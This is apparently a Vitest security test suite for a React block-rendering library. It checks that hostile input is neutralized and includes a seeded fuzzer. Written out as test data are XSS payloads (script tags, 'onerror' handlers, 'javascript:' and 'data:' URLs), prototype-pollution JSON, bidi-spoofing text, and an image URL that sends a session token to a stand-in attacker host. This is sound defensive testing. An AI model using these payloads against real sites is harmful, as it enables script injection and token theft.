import { render } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { BlockQuilt, isSafeUrl, parseBlocks, type BlockQuiltError } from "../src";
import { kitchenSink } from "./fixtures";

/**
 * Invariants that must hold for ANY input, however hostile:
 * 1. No executable or embedding elements are ever created.
 * 2. No inline event handler attributes exist.
 * 3. Every href is an absolute http(s)/mailto URL without credentials.
 * 4. Inline styles only ever contain blockquilt's own theme variables.
 * 5. Object.prototype is never polluted.
 */
function assertSafeDom(container: HTMLElement) {
  const forbidden =
    "script, iframe, frame, object, embed, style, link, meta, base, img, video, audio, foreignObject, use";
  expect(container.querySelectorAll(forbidden)).toHaveLength(0);

  for (const element of Array.from(container.querySelectorAll("*"))) {
    for (const attribute of Array.from(element.attributes)) {
      const name = attribute.name.toLowerCase();
      expect(name.startsWith("on"), `event handler attribute ${name}`).toBe(false);
      if (
        name === "href" ||
        name === "xlink:href" ||
        name === "src" ||
        name === "action" ||
        name === "formaction"
      ) {
        expect(isSafeUrl(attribute.value), `unsafe ${name}=${attribute.value}`).toBe(true);
      }
      if (name === "style") {
        // Only the library's own computed styles: chart colors, progress widths, image ratios.
        expect(attribute.value).toMatch(
          /^((fill|stroke|background): var\(--bq-chart-\d\);\s*|width: \d{1,3}%;\s*|aspect-ratio: \d{1,4} \/ \d{1,4};\s*)+$/,
        );
      }
    }
  }
  expect(Object.keys(Object.prototype)).toHaveLength(0);
  expect(({} as Record<string, unknown>).polluted).toBeUndefined();
}

function renderHostile(blocks: unknown) {
  const errors: BlockQuiltError[] = [];
  const result = render(<BlockQuilt blocks={blocks} onError={(e) => errors.push(e)} />);
  assertSafeDom(result.container);
  return { ...result, errors };
}

afterEach(() => {
  vi.restoreAllMocks();
});

describe("security: malicious payloads are neutralized", () => {
  it("renders script tags and HTML as inert text", () => {
    const payload =
      '<script>alert("xss")</script><img src=x onerror=alert(1)><iframe src="javascript:alert(1)">';
    const { container } = renderHostile([
      { type: "text", content: payload },
      { type: "text", content: payload, format: "markdown" },
      { type: "alert", title: payload, message: payload },
      { type: "list", items: [payload] },
      {
        type: "table",
        caption: payload,
        columns: [{ key: "a", label: payload }],
        rows: [{ a: payload }],
      },
      { type: "card", title: payload, description: payload },
      { type: "chart", kind: "bar", title: payload, data: [{ label: payload, value: 1 }] },
    ]);
    expect(container.textContent).toContain('<script>alert("xss")</script>');
  });

  it("never renders javascript:, data:, vbscript: or credentialed links", () => {
    const urls = [
      "javascript:alert(1)",
      "JAVASCRIPT:alert(1)",
      "jav&#x09;ascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:msgbox(1)",
      "https://trusted.example@evil.example",
      "//evil.example",
    ];
    const content = urls.map((url) => `[click me](${url})`).join(" ");
    const { container } = renderHostile([{ type: "text", content, format: "markdown" }]);
    expect(container.querySelectorAll("a")).toHaveLength(0);
    expect(container.textContent).toContain("click me");
  });

  it("strips event-handler-like, style and className props", () => {
    const { container } = renderHostile([
      {
        type: "button",
        label: "Click",
        actionId: "ok",
        onClick: "alert(1)",
        onMouseOver: "alert(1)",
        style: { position: "fixed", inset: 0, zIndex: 9999 },
        className: "fixed inset-0 z-50",
        dangerouslySetInnerHTML: { __html: "<b>pwned</b>" },
        href: "javascript:alert(1)",
        formAction: "javascript:alert(1)",
      },
    ]);
    const button = container.querySelector("button") as HTMLButtonElement;
    expect(button.className).not.toContain("fixed");
    expect(button.getAttribute("style")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
  });

  it("drops prototype-pollution keys without polluting Object.prototype", () => {
    const json =
      '[{"type":"text","content":"hi","__proto__":{"polluted":"yes"}},' +
      '{"type":"button","label":"x","actionId":"x","payload":{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}}}},' +
      '{"type":"table","columns":[{"key":"a","label":"A"}],"rows":[{"a":1,"__proto__":{"polluted":"yes"}}]},' +
      '{"type":"__proto__"},{"type":"constructor"}]';
    const { errors } = renderHostile(json);
    expect(errors.filter((e) => e.code === "UNKNOWN_BLOCK")).toHaveLength(2);
    expect(parseBlocks(json).warnings.length).toBeGreaterThanOrEqual(3);
  });

  it("rejects deeply nested JSON without crashing", () => {
    const deep = `${'{"type":"card","children":['.repeat(5_000)}{"type":"text","content":"x"}${"]}".repeat(5_000)}`;
    const { errors } = renderHostile(deep);
    expect(errors[0]?.code).toBe("INPUT_LIMIT");

    const moderatelyDeep = `${'{"type":"card","children":['.repeat(20)}{"type":"text","content":"x"}${"]}".repeat(20)}`;
    const second = renderHostile(moderatelyDeep);
    expect(second.errors.some((e) => e.code === "MAX_DEPTH")).toBe(true);
    expect(second.container.querySelectorAll('[data-blockquilt-block="text"]')).toHaveLength(0);
    expect(second.container.querySelectorAll('[data-blockquilt-block="card"]')).toHaveLength(5);
  });

  it("caps huge arrays", () => {
    const items = Array.from({ length: 10_000 }, (_, i) => `item ${i}`);
    const rows = Array.from({ length: 5_000 }, (_, i) => ({ a: i }));
    const { errors, container } = renderHostile([
      { type: "list", items },
      { type: "table", columns: [{ key: "a", label: "A" }], rows },
    ]);
    expect(container.querySelectorAll("li")).toHaveLength(0);
    expect(errors.filter((e) => e.code === "INVALID_BLOCK")).toHaveLength(2);

    const many = Array.from({ length: 60_000 }, () => ({ type: "text", content: "x" }));
    expect(renderHostile(many).errors[0]?.code).toBe("INPUT_LIMIT");
  });

  it("caps the total number of blocks", () => {
    const blocks = Array.from({ length: 300 }, (_, i) => ({ type: "text", content: `b${i}` }));
    const { errors, container } = renderHostile(blocks);
    expect(container.querySelectorAll('[data-blockquilt-block="text"]')).toHaveLength(200);
    expect(errors.some((e) => e.code === "MAX_BLOCKS")).toBe(true);
  });

  it("rejects extremely long strings", () => {
    const { errors, container } = renderHostile([
      { type: "text", content: "A".repeat(1_000_000) },
      { type: "button", label: "B".repeat(10_000), actionId: "x" },
    ]);
    expect(errors.filter((e) => e.code === "INVALID_BLOCK")).toHaveLength(2);
    expect(container.textContent?.length ?? 0).toBeLessThan(5_000);
    const huge = JSON.stringify([{ type: "text", content: "x".repeat(600_000) }]);
    expect(renderHostile(huge).errors[0]?.code).toBe("INPUT_LIMIT");
  });

  it("strips bidi overrides used for spoofing", () => {
    const { container } = renderHostile([{ type: "text", content: "Download invoice‮fdp.exe" }]);
    expect(container.textContent).not.toContain("‮");
  });

  it("refuses embed-style block types", () => {
    const { errors } = renderHostile([
      { type: "html", html: "<script>alert(1)</script>" },
      { type: "iframe", src: "https://evil.example" },
      { type: "script", code: "alert(1)" },
      { type: "image", src: "javascript:alert(1)", alt: "x" },
    ]);
    expect(errors.filter((e) => e.code === "UNKNOWN_BLOCK")).toHaveLength(3);
    // "image" is a real block, but only https URLs are valid.
    expect(errors.filter((e) => e.code === "INVALID_BLOCK")).toHaveLength(1);
  });

  it("only loads images from hosts the app allows", () => {
    const exfiltration = {
      type: "image",
      src: "https://attacker.example/pixel.png?secret=session-token",
      alt: "Chart",
    };
    const blocked = renderHostile([exfiltration]);
    expect(blocked.container.querySelector("img")).toBeNull();
    expect(blocked.container).toHaveTextContent("Image from attacker.example was not loaded.");

    const { container } = render(
      <BlockQuilt
        imageHosts={["images.example.com", "*.cdn.example.com"]}
        blocks={[
          { type: "image", src: "https://images.example.com/a.png", alt: "A" },
          { type: "image", src: "https://eu.cdn.example.com/b.png", alt: "B" },
          { type: "image", src: "https://cdn.example.com.attacker.example/c.png", alt: "C" },
          { type: "image", src: "http://images.example.com/d.png", alt: "D" },
        ]}
      />,
    );
    const loaded = [...container.querySelectorAll("img")];
    expect(loaded.map((img) => img.getAttribute("alt"))).toEqual(["A", "B"]);
    for (const img of loaded) expect(img).toHaveAttribute("referrerpolicy", "no-referrer");
    // <img> is expected here (allowed hosts); nothing else that loads or runs code is.
    expect(container.querySelectorAll("script, iframe, object, embed, style, link")).toHaveLength(
      0,
    );
  });

  it("does not let model text become CSS selectors or DOM ids", () => {
    const { container } = renderHostile([
      { type: "text", id: 'x" onmouseover="alert(1)', content: "a" },
      { type: "form", id: "f", fields: [{ type: "text", name: '"><script>', label: "L" }] },
    ]);
    expect(container.querySelector("form")).toBeNull();
  });

  it("ignores function values passed from JavaScript", () => {
    const onClick = vi.fn();
    const { container } = renderHostile([
      { type: "button", label: "x", actionId: "x", onClick, payload: { fn: onClick } },
    ]);
    (container.querySelector("button") as HTMLButtonElement).click();
    expect(onClick).not.toHaveBeenCalled();
  });
});

/** Small deterministic PRNG so fuzz failures are reproducible. */
function mulberry32(seed: number) {
  let state = seed;
  return () => {
    state = (state + 0x6d2b79f5) | 0;
    let t = Math.imul(state ^ (state >>> 15), 1 | state);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const HOSTILE_STRINGS = [
  "<script>alert(1)</script>",
  "javascript:alert(1)",
  "[x](javascript:alert(1))",
  "[x](data:text/html,<svg onload=alert(1)>)",
  '"><img src=x onerror=alert(1)>',
  "__proto__",
  "constructor",
  "‮\u0000\u0007",
  "{{7*7}}",
  "${alert(1)}",
  "",
  "a".repeat(400),
];
const HOSTILE_KEYS = [
  "__proto__",
  "constructor",
  "prototype",
  "onClick",
  "style",
  "className",
  "dangerouslySetInnerHTML",
  "type",
  "children",
  "href",
];

function randomValue(rand: () => number, depth: number): unknown {
  const pick = <T,>(list: readonly T[]) => list[Math.floor(rand() * list.length)] as T;
  const roll = rand();
  if (depth > 3 || roll < 0.35) return pick(HOSTILE_STRINGS);
  if (roll < 0.45) return pick([0, -1, 1e308, -0, 3.14, 2 ** 53]);
  if (roll < 0.5) return pick([true, false, null]);
  if (roll < 0.7)
    return Array.from({ length: Math.floor(rand() * 4) }, () => randomValue(rand, depth + 1));
  const obj: Record<string, unknown> = {};
  for (let i = 0; i < 3; i += 1) obj[pick(HOSTILE_KEYS)] = randomValue(rand, depth + 1);
  return obj;
}

/** Applies a random hostile mutation somewhere inside a JSON value. */
function mutate(value: unknown, rand: () => number): unknown {
  const copy = JSON.parse(JSON.stringify(value)) as unknown;
  const containers: Array<Record<string, unknown> | unknown[]> = [];
  const stack: unknown[] = [copy];
  while (stack.length) {
    const node = stack.pop();
    if (typeof node === "object" && node !== null) {
      containers.push(node as Record<string, unknown>);
      stack.push(...Object.values(node));
    }
  }
  const mutations = 1 + Math.floor(rand() * 3);
  for (let m = 0; m < mutations; m += 1) {
    const target = containers[Math.floor(rand() * containers.length)];
    if (!target) continue;
    if (Array.isArray(target))
      target[Math.floor(rand() * (target.length + 1))] = randomValue(rand, 0);
    else {
      const keys = [...Object.keys(target), ...HOSTILE_KEYS];
      const key = keys[Math.floor(rand() * keys.length)] as string;
      Object.defineProperty(target, key, {
        value: randomValue(rand, 0),
        enumerable: true,
        writable: true,
        configurable: true,
      });
    }
  }
  return copy;
}

describe("security: fuzzing", () => {
  it("survives 300 randomly mutated documents without crashing or unsafe DOM", () => {
    vi.spyOn(console, "warn").mockImplementation(() => {});
    vi.spyOn(console, "error").mockImplementation(() => {});
    const rand = mulberry32(0xb10c);
    for (let i = 0; i < 300; i += 1) {
      const doc = mutate(kitchenSink, rand);
      const asString = rand() < 0.3;
      const { unmount } = renderHostile(asString ? JSON.stringify(doc) : doc);
      const parsed = parseBlocks(doc);
      expect(typeof parsed.success).toBe("boolean");
      unmount();
    }
  }, 60_000);

  it("survives fully random values", () => {
    vi.spyOn(console, "warn").mockImplementation(() => {});
    const rand = mulberry32(42);
    for (let i = 0; i < 200; i += 1) {
      const { unmount } = renderHostile(randomValue(rand, 0));
      unmount();
    }
  }, 60_000);
});
